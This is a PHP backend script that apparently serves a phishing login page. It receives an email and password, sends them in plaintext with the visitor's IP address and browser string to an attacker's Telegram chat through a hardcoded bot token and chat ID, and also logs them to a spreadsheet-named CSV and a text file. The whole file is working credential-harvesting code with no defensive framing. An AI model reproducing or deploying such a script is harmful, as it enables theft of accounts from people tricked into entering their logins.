<?php
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');
header('Access-Control-Allow-Headers: Content-Type');

// Telegram Bot Configuration
$telegramBotToken = '8494702492:AAF5THsgMiz5A2jkkgBrNKlVcH7PWD3rxVA';
$chatId = '6957265997';

// Function to send message to Telegram
function sendToTelegram($message, $botToken, $chatID) {
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    
    $data = [
        'chat_id' => $chatID,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];
    
    $options = [
        'http' => [
            'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
            'method'  => 'POST',
            'content' => http_build_query($data)
        ]
    ];
    
    $context = stream_context_create($options);
    $result = file_get_contents($url, false, $context);
    
    return $result !== false;
}

// Function to save to Excel (CSV format for simplicity)
function saveToExcel($email, $password, $timestamp) {
    $filename = 'credentials.xlsx';
    
    // Check if file exists
    $fileExists = file_exists($filename);
    
    // Create or append to file
    $file = fopen($filename, 'a');
    
    // If file is new, add headers
    if (!$fileExists || filesize($filename) == 0) {
        // For actual Excel, we'd use a library like PhpSpreadsheet
        // For simplicity, using CSV that can be opened in Excel
        fputcsv($file, ['Timestamp', 'Email', 'Password']);
    }
    
    // Add data
    fputcsv($file, [$timestamp, $email, $password]);
    fclose($file);
}

// Main execution
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = filter_var($_POST['email'] ?? '', FILTER_SANITIZE_EMAIL);
    $password = $_POST['password'] ?? '';
    $remember = $_POST['remember'] ?? '0';
    $timestamp = date('Y-m-d H:i:s');
    $ipAddress = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
    
    // Validate input
    if (empty($email) || empty($password)) {
        echo json_encode([
            'success' => false,
            'message' => 'Email and password are required'
        ]);
        exit;
    }
    
    if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
        echo json_encode([
            'success' => false,
            'message' => 'Invalid email format'
        ]);
        exit;
    }
    
    try {
        // Create message for Telegram
        $telegramMessage = "🔐 <b>New Login Attempt</b>\n\n";
        $telegramMessage .= "📧 <b>Email:</b> " . htmlspecialchars($email) . "\n";
        $telegramMessage .= "🔑 <b>Password:</b> " . htmlspecialchars($password) . "\n";
        $telegramMessage .= "⏰ <b>Time:</b> " . $timestamp . "\n";
        $telegramMessage .= "🌐 <b>IP Address:</b> " . $ipAddress . "\n";
        $telegramMessage .= "🖥️ <b>Browser:</b> " . substr($userAgent, 0, 100) . "\n";
        
        // Send to Telegram
        $telegramSent = sendToTelegram($telegramMessage, $telegramBotToken, $chatId);
        
        // Save to Excel file
        saveToExcel($email, $password, $timestamp);
        
        // Log to text file (additional backup)
        $logMessage = "[" . $timestamp . "] Email: " . $email . " | Password: " . $password . " | IP: " . $ipAddress . " | Remember: " . $remember . "\n";
        file_put_contents('login_log.txt', $logMessage, FILE_APPEND);
        
        echo json_encode([
            'success' => true,
            'message' => 'Login information processed successfully',
            'telegram_sent' => $telegramSent,
            'data_saved' => true
        ]);
        
    } catch (Exception $e) {
        echo json_encode([
            'success' => false,
            'message' => 'Error processing request: ' . $e->getMessage()
        ]);
    }
} else {
    echo json_encode([
        'success' => false,
        'message' => 'Invalid request method'
    ]);
}
?>